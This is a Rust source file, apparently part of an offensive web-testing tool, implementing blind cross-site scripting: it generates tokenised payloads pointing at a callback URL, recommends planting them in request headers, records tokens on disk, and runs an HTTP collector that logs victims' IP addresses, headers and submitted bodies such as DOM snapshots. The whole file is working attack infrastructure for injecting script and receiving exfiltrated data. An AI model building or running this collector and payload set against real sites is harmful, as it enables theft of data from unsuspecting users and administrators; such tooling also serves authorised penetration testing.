//! Blind XSS: tokenised payload generation (polyglot + DOM-snapshot),
//! on-disk token->label persistence, and a self-hosted callback collector.

use crate::payloads;
use anyhow::Result;
use serde::Serialize;
use std::collections::BTreeMap;
use tokio::io::{AsyncReadExt, AsyncWriteExt};

pub const TOKENS_DB: &str = "blind_xss_tokens.json";
pub const HITS_LOG: &str = "blind_xss_hits.jsonl";

#[derive(Serialize)]
pub struct BlindSet {
    pub token: String,
    pub label: String,
    pub payloads: Vec<String>,
    pub also_try_in_headers: Vec<String>,
    pub token_db: String,
}

pub fn generate(callback: &str, label: &str) -> BlindSet {
    let token = payloads::random_marker(12);
    save_token(&token, label, callback);
    BlindSet {
        payloads: payloads::blind_token(callback, &token),
        token,
        label: label.to_string(),
        also_try_in_headers: vec!["User-Agent".into(), "Referer".into(), "X-Forwarded-For".into()],
        token_db: TOKENS_DB.into(),
    }
}

fn save_token(token: &str, label: &str, callback: &str) {
    let mut db: BTreeMap<String, serde_json::Value> = std::fs::read_to_string(TOKENS_DB)
        .ok()
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default();
    db.insert(
        token.to_string(),
        serde_json::json!({"label": label, "callback_url": callback,
            "generated_unix": std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0)}),
    );
    let _ = std::fs::write(TOKENS_DB, serde_json::to_string_pretty(&db).unwrap_or_default());
}

fn lookup_label(path: &str) -> Option<String> {
    let db: BTreeMap<String, serde_json::Value> =
        serde_json::from_str(&std::fs::read_to_string(TOKENS_DB).ok()?).ok()?;
    db.iter()
        .find(|(tok, _)| path.contains(tok.as_str()))
        .and_then(|(_, v)| v.get("label")?.as_str().map(|s| s.to_string()))
}

/// Minimal HTTP collector: logs GET/POST hits (with token->label lookup)
/// to blind_xss_hits.jsonl and replies with a JS no-op.
pub async fn listen(host: &str, port: u16) -> Result<()> {
    let listener = tokio::net::TcpListener::bind((host, port)).await?;
    println!("[*] Blind XSS collector listening on {host}:{port} (hits -> {HITS_LOG}, tokens -> {TOKENS_DB})");
    println!("[*] Ctrl+C to stop");
    loop {
        let (mut sock, addr) = listener.accept().await?;
        tokio::spawn(async move {
            let mut buf = vec![0u8; 65536];
            let n = sock.read(&mut buf).await.unwrap_or(0);
            let raw = String::from_utf8_lossy(&buf[..n]).to_string();
            let mut parts = raw.splitn(2, "\r\n\r\n");
            let head = parts.next().unwrap_or("");
            let body = parts.next().unwrap_or("");
            let path = head
                .lines()
                .next()
                .and_then(|l| l.split_whitespace().nth(1))
                .unwrap_or("/")
                .to_string();
            let label = lookup_label(&path);
            let hit = serde_json::json!({
                "time_unix": std::time::SystemTime::now()
                    .duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0),
                "path": path, "client_ip": addr.ip().to_string(),
                "matched_label": label, "body": body.chars().take(5000).collect::<String>(),
                "headers": head.lines().skip(1).collect::<Vec<_>>(),
            });
            println!("[HIT] {} from {}{}", hit["path"], addr.ip(),
                label.as_ref().map(|l| format!(" (label: {l})")).unwrap_or_default());
            use std::io::Write;
            if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open(HITS_LOG) {
                let _ = writeln!(f, "{hit}");
            }
            let _ = sock
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Type: application/javascript\r\nAccess-Control-Allow-Origin: *\r\nContent-Length: 5\r\n\r\n// ok")
                .await;
        });
    }
}
